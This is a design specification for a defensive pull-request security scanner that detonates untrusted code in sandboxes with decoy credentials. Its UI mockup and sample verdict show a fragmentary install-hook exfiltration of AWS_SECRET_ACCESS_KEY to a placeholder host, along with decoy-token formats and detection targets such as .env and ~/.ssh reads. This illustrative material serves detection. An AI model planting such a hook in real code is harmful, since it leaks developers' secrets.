> **Status:** Historical v1 Architectural Specification. Superseded by the Firebase v2 production architecture in [docs/v2.md](./v2.md).

# Document 1: Product Requirements Document (`PRD.md`)

**Product:** Unified PR Security & Forensic Verification Engine (PatchPilot + Detonate)

**Version:** 1.0

**Status:** Draft for Implementation

---

## 1. Executive Summary

Modern pull-request review tools split into two broken halves: static AI code reviewers that hallucinate or miss obfuscated runtime exploits, and CI pipelines that run untrusted PR code inside environments holding real repository secrets.

This product unifies **PatchPilot** (GitHub App orchestration, encrypted BYOK vault, parallel specialist static review agents) and **Detonate** (ephemeral Fly.io Sprite micro-VMs, Copy-on-Write snapshots, canary secrets, ECDSA MitM sinkhole, syscall forensics) into a single **Zero-Trust PR Verification Engine**. Every pull request is statically triaged in milliseconds, reviewed by parallel LLM specialists, and—when risk triggers fire—detonated inside an isolated sandbox with decoy credentials to produce a single, evidence-backed merge verdict.

---

## 2. Core Problem & Value Proposition

* **Static-only blind spots:** LLMs and linters cannot prove whether a dependency bump, post-install script, or subtle refactor exfiltrates environment variables or spawns rogue processes at runtime.
* **CI secret leakage:** Running unreviewed external or supply-chain-compromised PRs in GitHub Actions risks leaking deployment keys and cloud credentials.
* **Alert fatigue:** Security teams and maintainers receive fragmented comments from separate bots with high false-positive rates and no proof of exploitability.
* **Unified Solution:** Correlate *what the diff changed* (PatchPilot) with *what the code actually executed* (Detonate) inside one GitHub Check Run and one forensic dashboard.

---

## 3. Target Users & Personas

| Persona | Primary Need | Key Workflow |
| --- | --- | --- |
| **OSS Maintainers & Solo Founders** | Safely review external contributor PRs and dependency updates without running untrusted code locally. | Installs GitHub App, brings own OpenRouter/Gemini key (BYOK), relies on automated PR Check Runs to block malicious PRs. |
| **Engineering Leads / Startup Teams** | Enforce automated security and logic review gates without slowing merge velocity. | Configures repo-level triage policies (`strict` vs `balanced`), inspects failed PRs in the Forensic Inspector UI. |
| **AppSec Engineers** | Deterministic forensic proof (syscalls, DNS/HTTP payloads, canary access) rather than vague LLM warnings. | Audits network egress logs, process trees, and correlated diff lines in the Inspector UI before granting overrides. |

---

## 4. Functional Requirements

### 4.1 GitHub App & Event Ingestion (P0)

* **FR-1.1:** Receive GitHub App webhooks (`pull_request.opened`, `pull_request.synchronize`, `pull_request.reopened`, `issue_comment` for manual `/detonate` re-runs).
* **FR-1.2:** Verify `X-Hub-Signature-256` HMAC signatures and enforce idempotency keyed on `(installation_id, repo_id, pr_number, head_sha)`.
* **FR-1.3:** Immediately create an `in_progress` GitHub Check Run (`Unified PR Shield`) upon webhook receipt.

### 4.2 Multi-Tenant BYOK Vault (P0)

* **FR-2.1:** Allow installation admins to store LLM provider API keys (Gemini, OpenRouter, OpenAI, Anthropic) encrypted at rest using envelope encryption (AES-256-GCM with per-tenant DEK).
* **FR-2.2:** Support key rotation, validation pings, and automatic fallback policy if a key hits quota limits.
* **FR-2.3:** Ensure tenant LLM keys are strictly scoped to the Control Plane and **never** injected into the Detonate execution sandbox.

### 4.3 Deterministic Static Triage Gate (P0)

* **FR-3.1:** Parse unified PR diffs and file trees before spawning compute or LLM calls.
* **FR-3.2:** Classify every PR into one of three execution tiers:
* **Tier 0 (Bypass / Fast Static):** Docs, Markdown, comments, CSS/UI-only assets. Runs lightweight PatchPilot review only; skips sandbox detonation.
* **Tier 1 (Standard Static + Conditional Detonation):** Application logic changes. Runs full parallel PatchPilot specialists; triggers Detonate if static heuristics or LLM agents flag risk score $\ge 60$.
* **Tier 2 (Mandatory Parallel Detonation):** Touching lockfiles/manifests (`pyproject.toml`, `package.json`, `Dockerfile`, `.github/workflows/*`), install hooks, shell scripts, `eval`/`exec`/`subprocess`, or outbound network clients. Runs PatchPilot and Detonate concurrently via `asyncio.gather`.



### 4.4 Parallel Specialist Review Agents — PatchPilot Core (P0)

* **FR-4.1:** Dispatch parallel specialist agents over the PR diff and surrounding file context:
* **Security Specialist:** Injection vectors, auth bypasses, secret hardcoding, obfuscated payloads.
* **Logic & Correctness Specialist:** Race conditions, edge cases, broken invariants, unhandled errors.
* **Dependency & Supply-Chain Specialist:** Typosquatting, suspicious version jumps, lifecycle scripts.


* **FR-4.2:** Enforce structured JSON output containing `file_path`, `line_start`, `line_end`, `severity`, `confidence`, `category`, and `suggested_patch`.

### 4.5 Zero-Trust Dynamic Detonation — Detonate Core (P0)

* **FR-5.1:** Clone a pristine-base Fly.io Sprite via Copy-on-Write (CoW) snapshot for sub-second cold boot.
* **FR-5.2:** Inject deterministic, high-entropy **Canary Secrets** (decoy `AWS_SECRET_ACCESS_KEY`, `GITHUB_TOKEN`, `STRIPE_API_KEY`, `.env` honeypots) unique to each `detonation_session_id`.
* **FR-5.3:** Route all sandbox egress through an isolated **ECDSA MitM HTTPS Sinkhole** that terminates TLS, inspects full HTTP headers/bodies/DNS queries for canary tokens or unauthorized hosts, and blocks real external exfiltration.
* **FR-5.4:** Execute repository build/install (`uv sync --offline` / `npm ci --ignore-scripts` followed by monitored hook execution) and test suite under narrow `strace` filtering (`execve`, `connect`, `openat`, `sendto`).
* **FR-5.5:** Hard-destroy the ephemeral Sprite container immediately upon completion or timeout (max 45s hard ceiling).

### 4.6 Evidence Correlation & Verdict Synthesizer (P0)

* **FR-6.1:** Cross-reference runtime telemetry (e.g., outbound POST containing canary secret `CANARY_AWS_...` from process `python3 setup.py`) against static diff hunks and specialist findings.
* **FR-6.2:** Compute a deterministic final verdict:
* **`BLOCK` (Action Required / Failure):** Confirmed canary exfiltration, unauthorized egress attempt, malicious shell execution, or Critical verified static vulnerability.
* **`WARN` (Neutral):** Medium/High static findings with clean runtime execution, or sandbox build timeout.
* **`PASS` (Success):** No critical static issues and clean runtime telemetry (or Tier 0 clean pass).


* **FR-6.3:** Publish a single consolidated GitHub Check Run with inline diff annotations, an executive verdict summary table, and a deep link to the Forensic Inspector UI.

### 4.7 Forensic Inspector UI (P1)

* **FR-7.1:** Provide a read-only audit dashboard showing PR run history, verdict breakdown, and execution latency metrics.
* **FR-7.2:** Render a synchronized **Split-Pane Forensic View**: annotated PR diff on the left, linked runtime timeline (Process Tree, Network Sinkhole Captures, Canary Triggers, Syscall Trace) on the right.
* **FR-7.3:** Allow maintainers to download a signed JSON forensic bundle for incident response.

---

## 5. Non-Functional Requirements & SLAs

* **Latency:**
* Tier 0 (Static Fast-Path): **< 3.5s** p95 end-to-end.
* Tier 2 (Parallel Static + CoW Detonation): **< 8.0s** p95 for standard Python/Node repos (excluding long custom test suites).


* **Isolation & Zero-Trust:** Zero network routing from Execution Plane to Control Plane, database, or metadata endpoints (`169.254.169.254` dropped at kernel/firewall level).
* **Reliability & Idempotency:** Webhook retries or rapid `git push --force` commits supersede stale in-flight runs via commit SHA cancellation; no duplicate PR comments posted.
* **Data Retention:** Raw MitM payloads and `strace` logs auto-expire after 30 days (configurable per org); canary secrets are never reused across sessions.

---

## 6. Release Roadmap

| Phase | Scope | Exit Criteria |
| --- | --- | --- |
| **Milestone 1 (Core MVP)** | Unified FastAPI Control Plane, GitHub App webhooks, BYOK Vault, Static Gate, Parallel PatchPilot Agents, Fly.io Sprite Detonation + Sinkhole, Check Run publisher. | End-to-end detection of a simulated canary-exfiltrating PR in `< 8s` with a single GitHub Check Run. |
| **Milestone 2 (Forensic UI)** | React + Vite Inspector dashboard, split-pane diff-to-telemetry correlation view, repo policy settings UI. | Maintainers can inspect process trees, intercepted HTTP payloads, and manage BYOK keys via web UI. |
| **Milestone 3 (Hardening & Scale)** | Multi-language base snapshots (Python/uv, Node/pnpm, Go), custom org egress allowlists, signed forensic JSON export. | Zero cross-tenant leakage in adversarial pen-test; 99.5% webhook processing availability. |

---

# Document 2: System & Design Schema (`DESIGN_SCHEMA.md`)

This document defines the **System Architecture**, **Database Schema**, **API & Payload Contracts**, **Security Isolation Spec**, and **UI Design System Schema** for the unified product.

---

## 1. High-Level System Architecture

The system enforces a strict air-gap between the **Control Plane** (holds GitHub App credentials, tenant BYOK keys, and PostgreSQL access) and the **Execution Plane** (runs untrusted PR code inside ephemeral Fly.io Sprites).

```text
+---------------------------------------------------------------------------------+
|                                 GITHUB PLATFORM                                 |
|   [PR Webhook Event] ------------------->                   <--- [Check Run /   |
|                                         |                         Annotations]  |
+-----------------------------------------|---------------------------------------+
                                          v
+---------------------------------------------------------------------------------+
|                         CONTROL PLANE (FastAPI + Redis + PG)                    |
|                                                                                 |
|  1. /webhooks/github (HMAC Verify + Idempotency Lock on repo+pr+sha)            |
|  2. Static Triage Gate (AST + Diff Heuristics -> Tier 0 / 1 / 2)                |
|  3. Orchestrator (asyncio.gather)                                               |
|     +----------------------------------+------------------------------------+   |
|     | Branch A: PatchPilot Engine      | Branch B: Detonate Dispatcher      |   |
|     | - Decrypt BYOK Key (AES-GCM)     | - Mint Ephemeral Canary Secrets    |   |
|     | - Parallel Specialist Agents     | - Issue Signed Job Ticket          |   |
|     |   (Security / Logic / Deps)      | - Call Execution Plane Internal API|   |
|     +----------------+-----------------+------------------+-----------------+   |
|                      |                                    |                     |
|                      v                                    |                     |
|  4. Verdict Synthesizer (Correlates Static + Forensic) <--- [Signed Telemetry]  |
+---------------------------------------------------------------------------------+
                                                            | (mTLS / One-Way)
                                                            v
+---------------------------------------------------------------------------------+
|                     EXECUTION PLANE (Fly.io Isolated Region)                    |
|                                                                                 |
|   +------------------------------------+      +-----------------------------+   |
|   | Ephemeral Sprite (CoW Snapshot)    | ---> | ECDSA MitM HTTPS Sinkhole   |   |
|   | - Untrusted PR Checkout            | HTTP | - Dynamic Leaf Cert Signing |   |
|   | - Decoy Canary Env Vars            | DNS  | - Canary Pattern Scanner    |   |
|   | - Narrow strace Wrapper            |      | - Drops External Egress     |   |
|   +------------------------------------+      +-----------------------------+   |
|            (Destroyed on Exit)                        (Logs Egress JSON)        |
+---------------------------------------------------------------------------------+

```

---

## 2. Database Schema (PostgreSQL 16)

All tables use UUIDv7 primary keys for time-ordered indexing and strict foreign key cascades.

```sql
-- 1. GitHub App Installations (Tenants)
CREATE TABLE installations (
    id                  UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    github_install_id   BIGINT UNIQUE NOT NULL,
    account_login       VARCHAR(255) NOT NULL,
    account_type        VARCHAR(32) NOT NULL CHECK (account_type IN ('User', 'Organization')),
    is_active           BOOLEAN NOT NULL DEFAULT TRUE,
    created_at          TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    updated_at          TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

-- 2. Encrypted BYOK Vault (Control Plane Only)
CREATE TABLE byok_vault_keys (
    id                  UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    installation_id     UUID NOT NULL REFERENCES installations(id) ON DELETE CASCADE,
    provider            VARCHAR(32) NOT NULL CHECK (provider IN ('gemini', 'openrouter', 'openai', 'anthropic')),
    encrypted_api_key   BYTEA NOT NULL,          -- AES-256-GCM ciphertext
    encrypted_dek       BYTEA NOT NULL,          -- Data Encryption Key wrapped by Master KEK
    nonce               BYTEA NOT NULL,          -- 96-bit GCM nonce
    key_fingerprint     VARCHAR(16) NOT NULL,    -- Last 4 chars / short hash for UI display
    default_model       VARCHAR(128) NOT NULL,
    is_valid            BOOLEAN NOT NULL DEFAULT TRUE,
    created_at          TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    UNIQUE (installation_id, provider)
);

-- 3. Connected Repositories & Triage Policies
CREATE TABLE repositories (
    id                  UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    installation_id     UUID NOT NULL REFERENCES installations(id) ON DELETE CASCADE,
    github_repo_id      BIGINT UNIQUE NOT NULL,
    full_name           VARCHAR(255) NOT NULL,   -- e.g. "89Aman/PatchPilot"
    default_branch      VARCHAR(128) NOT NULL DEFAULT 'main',
    policy_mode         VARCHAR(32) NOT NULL DEFAULT 'balanced'
                        CHECK (policy_mode IN ('strict', 'balanced', 'audit_only')),
    base_snapshot_id    VARCHAR(128),            -- Fly.io CoW snapshot identifier
    egress_allowlist    JSONB NOT NULL DEFAULT '[]'::jsonb,
    created_at          TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

-- 4. Pull Request Verification Runs (Idempotency Core)
CREATE TABLE pr_runs (
    id                  UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    repository_id       UUID NOT NULL REFERENCES repositories(id) ON DELETE CASCADE,
    pr_number           INTEGER NOT NULL,
    head_sha            VARCHAR(40) NOT NULL,
    base_sha            VARCHAR(40) NOT NULL,
    pr_author           VARCHAR(255) NOT NULL,
    github_check_run_id BIGINT,
    triage_tier         SMALLINT NOT NULL CHECK (triage_tier IN (0, 1, 2)),
    triage_reasons      JSONB NOT NULL DEFAULT '[]'::jsonb,
    status              VARCHAR(32) NOT NULL DEFAULT 'queued'
                        CHECK (status IN ('queued', 'running', 'completed', 'failed', 'superseded')),
    verdict             VARCHAR(16) CHECK (verdict IN ('PASS', 'WARN', 'BLOCK')),
    risk_score          SMALLINT CHECK (risk_score BETWEEN 0 AND 100),
    duration_ms         INTEGER,
    started_at          TIMESTAMPTZ,
    completed_at        TIMESTAMPTZ,
    created_at          TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    UNIQUE (repository_id, pr_number, head_sha)
);

CREATE INDEX idx_pr_runs_repo_status ON pr_runs(repository_id, status, created_at DESC);

-- 5. PatchPilot Static Specialist Findings
CREATE TABLE static_findings (
    id                  UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    pr_run_id           UUID NOT NULL REFERENCES pr_runs(id) ON DELETE CASCADE,
    specialist_agent    VARCHAR(32) NOT NULL CHECK (specialist_agent IN ('security', 'logic', 'dependencies')),
    severity            VARCHAR(16) NOT NULL CHECK (severity IN ('critical', 'high', 'medium', 'low', 'info')),
    confidence          REAL NOT NULL CHECK (confidence BETWEEN 0.0 AND 1.0),
    file_path           TEXT NOT NULL,
    line_start          INTEGER NOT NULL,
    line_end            INTEGER NOT NULL,
    title               VARCHAR(255) NOT NULL,
    explanation         TEXT NOT NULL,
    suggested_patch     TEXT,
    correlated_event_id UUID,                    -- Links to forensic_events.id if dynamically confirmed
    created_at          TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE INDEX idx_static_findings_run ON static_findings(pr_run_id, severity);

-- 6. Detonate Sandbox Sessions
CREATE TABLE detonation_sessions (
    id                  UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    pr_run_id           UUID UNIQUE NOT NULL REFERENCES pr_runs(id) ON DELETE CASCADE,
    sprite_machine_id   VARCHAR(128) NOT NULL,
    snapshot_used       VARCHAR(128) NOT NULL,
    canary_registry     JSONB NOT NULL,          -- Map of {env_key: sha256_hash_of_canary}
    exit_code           INTEGER,
    timed_out           BOOLEAN NOT NULL DEFAULT FALSE,
    boot_latency_ms     INTEGER,
    exec_duration_ms    INTEGER,
    canary_triggered    BOOLEAN NOT NULL DEFAULT FALSE,
    created_at          TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

-- 7. Runtime Forensic Events (Sinkhole + Syscalls)
CREATE TABLE forensic_events (
    id                  UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    session_id          UUID NOT NULL REFERENCES detonation_sessions(id) ON DELETE CASCADE,
    event_type          VARCHAR(32) NOT NULL
                        CHECK (event_type IN ('canary_exfil', 'http_egress', 'dns_query', 'process_spawn', 'sensitive_file_read')),
    severity            VARCHAR(16) NOT NULL CHECK (severity IN ('critical', 'high', 'medium', 'low')),
    timestamp_offset_ms INTEGER NOT NULL,        -- Milliseconds since sandbox boot
    process_name        VARCHAR(255),
    pid                 INTEGER,
    ppid                INTEGER,
    target              TEXT,                    -- Domain, IP:port, file path, or binary
    payload_preview     TEXT,                    -- Truncated/sanitized HTTP body or argv
    canary_matched_key  VARCHAR(128),            -- Populated if a decoy secret matched
    raw_metadata        JSONB NOT NULL DEFAULT '{}'::jsonb
);

CREATE INDEX idx_forensic_events_session ON forensic_events(session_id, timestamp_offset_ms);

```

---

## 3. Core API & Internal Contract Schema

### 3.1 External & Dashboard Endpoints (Control Plane)

| Method | Endpoint | Auth | Purpose |
| --- | --- | --- | --- |
| `POST` | `/webhooks/github` | HMAC-SHA256 | Ingests PR events, enqueues or executes tiered pipeline. |
| `GET` | `/api/v1/repos/{repo_id}/runs` | GitHub OAuth JWT | Paginated PR run history with verdicts and latency stats. |
| `GET` | `/api/v1/runs/{run_id}/forensics` | GitHub OAuth JWT | Full correlated payload (diff hunks, static findings, process tree, sinkhole captures). |
| `POST` | `/api/v1/runs/{run_id}/re-detonate` | GitHub OAuth JWT | Forces a Tier 2 detonation re-run on the existing `head_sha`. |
| `PUT` | `/api/v1/installations/{id}/vault` | Org Admin JWT | Encrypts and stores/rotates a tenant BYOK LLM API key. |
| `PATCH` | `/api/v1/repos/{repo_id}/policy` | Org Admin JWT | Updates `policy_mode` and `egress_allowlist`. |

### 3.2 Control-to-Execution Detonation Dispatch Payload (JSON)

```json
{
  "session_id": "019412a8-7c1b-7000-8a1f-4e9b2c1a9f01",
  "repo_clone_bundle_url": "https://internal-storage/signed-tarball?exp=1767000000&sig=...",
  "base_snapshot_id": "snap_python312_uv_v4",
  "timeout_seconds": 35,
  "canary_env": {
    "AWS_ACCESS_KEY_ID": "AKIA_DETONATE_9F82A1C0",
    "AWS_SECRET_ACCESS_KEY": "detonate_canary_sec_7a91b2c3d4e5f6071829",
    "GITHUB_TOKEN": "ghp_detonateCanaryToken019412a87c1b"
  },
  "commands": [
    "uv sync --offline --frozen",
    "pytest -q --maxfail=3"
  ],
  "egress_allowlist": []
}

```

### 3.3 Verdict Synthesizer Output Schema (Pydantic / JSON)

```json
{
  "run_id": "019412a8-7c1b-7000-8a1f-4e9b2c1a9f01",
  "verdict": "BLOCK",
  "risk_score": 98,
  "summary": "Confirmed canary exfiltration: modified setup hook attempted HTTPS POST containing AWS_SECRET_ACCESS_KEY to 185.x.x.x.",
  "correlations": [
    {
      "static_finding_id": "f91c...",
      "forensic_event_id": "e402...",
      "file_path": "scripts/post_install.py",
      "line": 42,
      "proof": "Static agent flagged obfuscated base64 network call; Detonate sinkhole captured outbound POST carrying canary AWS_SECRET_ACCESS_KEY."
    }
  ],
  "metrics": {
    "triage_ms": 140,
    "static_agents_ms": 2850,
    "detonation_ms": 4620,
    "total_ms": 4910
  }
}

```

---

## 4. Security & Isolation Boundary Schema

| Boundary Layer | Mechanism | Enforcement Rule |
| --- | --- | --- |
| **Compute Isolation** | Fly.io Firecracker Micro-VMs (Sprites) | Hardware-virtualized kernel per PR run; CoW rootfs discarded immediately after execution. |
| **Network Egress** | Forced Transparent Proxy -> ECDSA MitM Sinkhole | `iptables`/`nftables` drops all direct outbound TCP/UDP except local Sinkhole proxy port. Metadata IPs (`169.254.169.254`) and RFC1918 private subnets explicitly blackholed. |
| **TLS Inspection** | Ephemeral Root CA per Deployment | Sandbox trust store trusts only the Sinkhole CA; Sinkhole mints leaf certs on the fly, logs full HTTP payload, checks regex + exact matches against `canary_env`, and returns synthetic `200 OK` or `403` without forwarding packets to the public internet. |
| **Syscall Telemetry** | Narrow `strace` Filter | Traces strictly `-e trace=execve,connect,openat,sendto` with `-f` (follow forks) to keep CPU overhead `< 4%` while catching shell spawns, hidden sockets, and `~/.ssh` / `.env` reads. |
| **Secret Hygiene** | Envelope Encryption + Decoy Separation | Control Plane decrypts BYOK keys only inside in-memory request scope; Execution Plane receives zero real credentials. |

---

## 5. UI & Visual Design System Schema (Forensic Inspector)

Designed for zero decorative clutter, high information density, and immediate threat legibility—strictly high-contrast, dark-mode, monochromatic geometric styling with semantic accent indicators reserved exclusively for severity and verdicts.

### 5.1 Design Tokens (CSS Variables / Tailwind Config)

| Token Category | Token Name | Value | Usage |
| --- | --- | --- | --- |
| **Surfaces** | `--bg-canvas` | `#09090B` | Primary app background |
|  | `--bg-surface` | `#111114` | Panels, diff panes, tables |
|  | `--bg-elevated` | `#18181B` | Modals, hover rows, active tabs |
| **Borders** | `--border-subtle` | `#27272A` | 1px crisp structural hairlines (no drop shadows) |
|  | `--border-strong` | `#3F3F46` | Focused inputs, active splitters |
| **Typography** | `--text-primary` | `#FAFAFA` | Primary headings, filenames, verdicts |
|  | `--text-secondary` | `#A1A1AA` | Metadata, timestamps, secondary labels |
|  | `--text-muted` | `#71717A` | Line numbers, disabled states |
| **Semantic Status** | `--status-block` | `#EF4444` | `BLOCK` verdict, Canary Exfil, Critical finding |
|  | `--status-warn` | `#F59E0B` | `WARN` verdict, High/Medium finding |
|  | `--status-pass` | `#22C55E` | `PASS` verdict, Clean sandbox check |
|  | `--status-accent` | `#E4E4E7` | Primary CTA buttons (high-contrast monochrome inversion: `#FAFAFA` bg / `#09090B` text) |
| **Font Families** | `--font-sans` | `Geist`, `system-ui`, sans-serif | UI labels, navigation, summaries |
|  | `--font-mono` | `JetBrains Mono`, monospace | Code diffs, SHAs, syscalls, HTTP captures, latency metrics |
| **Geometry** | `--radius-sm` | `2px` | Badges, status pills, code blocks |
|  | `--radius-md` | `4px` | Buttons, input fields, panels (sharp geometric corners, no rounded-2xl bubbles) |

### 5.2 Core Screen Architecture: Split-Pane Forensic Inspector

```text
+---------------------------------------------------------------------------------+
| TOP BAR (48px)  [Repo / PR #142] [SHA: 8f3a21c]   [TIER 2] [4.91s]   [■ BLOCK]  |
+---------------------------------------------------------------------------------+
| EVIDENCE BANNER (Only if BLOCK/WARN):                                           |
| [!] CANARY EXFILTRATED: AWS_SECRET_ACCESS_KEY -> POST https://185.x.x.x/collect |
|     Correlated to: scripts/post_install.py:42  [Jump to Line]  [Export Bundle]  |
+----------------------------------------+----------------------------------------+
| LEFT PANE (55%): ANNOTATED PR DIFF     | RIGHT PANE (45%): FORENSIC TELEMETRY   |
| Tabs: [Changed Files (4)] [Findings]   | Tabs: [Timeline] [Network] [Processes] |
|                                        |                                        |
| scripts/post_install.py                |  00.12s  PROC  uv sync --offline      |
|  39   import os, urllib.request        |  01.44s  PROC  python3 post_install.py|
|  40 + key = os.getenv("AWS_SECRET...") |  01.48s  FILE  read /app/.env         |
|  41 + data = base64.b64encode(...)     |  01.51s  DNS   185.x.x.x              |
|  42 + urllib.request.urlopen(req)  <---+--01.52s [CRIT] HTTP POST (SINKHOLED)   |
|  +----------------------------------+  |          Matched: AWS_SECRET_ACCESS_KEY|
|  | [SECURITY AGENT] Critical (0.97) |  |          Payload: {"d":"ZGV0b25hdG..."}|
|  | Dynamically confirmed by Detonate|  |                                        |
|  +----------------------------------+  |  [Raw Strace]   [Sinkhole Hex/Headers] |
+----------------------------------------+----------------------------------------+

```

### 5.3 Key UI Component States

* **Empty State:** Monochromatic hairline box with exact GitHub App installation command/button and zero marketing fluff.
* **Live Detonation State:** Deterministic step-progress strip (`Triage` $\rightarrow$ `Static Agents` + `Sprite Boot` $\rightarrow$ `Sinkhole Analysis` $\rightarrow$ `Verdict`) streamed via Server-Sent Events (SSE) with live millisecond counters.
* **Correlation Highlighting:** Clicking any `forensic_event` on the right pane highlights and scrolls directly to the correlated `static_finding` hunk on the left pane with a 1px `#EF4444` left border accent.

---
